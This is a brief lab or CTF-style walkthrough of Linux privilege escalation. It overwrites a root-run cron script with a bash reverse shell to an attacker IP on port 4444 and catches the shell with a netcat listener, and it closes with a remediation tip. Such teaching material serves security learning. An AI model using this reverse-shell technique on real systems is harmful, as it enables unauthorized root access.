**Privilege Escalation with CRON Jobs**

Another opportunity to escalate your privileges is through cron jobs. How can you see them?

Typing cat /etc/crontab on the target machine will show you which tasks or scripts are running in the background.

When we look into the crontab, we see different paths, such as:

`/antivirus.sh`

`/home/karen/backup.sh`

`/tmp/test.py`

In this case, you'll notice that all of them are run by root. So, what's the way to make our user Karen root? Well, if you keep investigating, it's easier than it seems. I just typed:

`nano /home/karen/backup.sh`

 
 It contains code that looks like this:

 `#!/bin/bash`

`cd /home/admin/1/2/3/Results`

`zip -r /home/admin/download.zip ./*`


So why not replace it with:

`#!/bin/bash`

`bash -i >& /dev/tcp/LOCAL_MACHINE_IP/4444 0>&1`

Then, we give the file the right permissions with `chmod +x /home/karen/backup.sh`


This will allow us to get a reverse shell with root privileges on our attacker machine, just by using netcat:


`nc -lvnp 4444`


**Remediation**: Restrict the script's permissions (`chown root:root + chmod 700`) and its directory, and periodically audit root cron jobs to prevent references to files writable by unprivileged users.
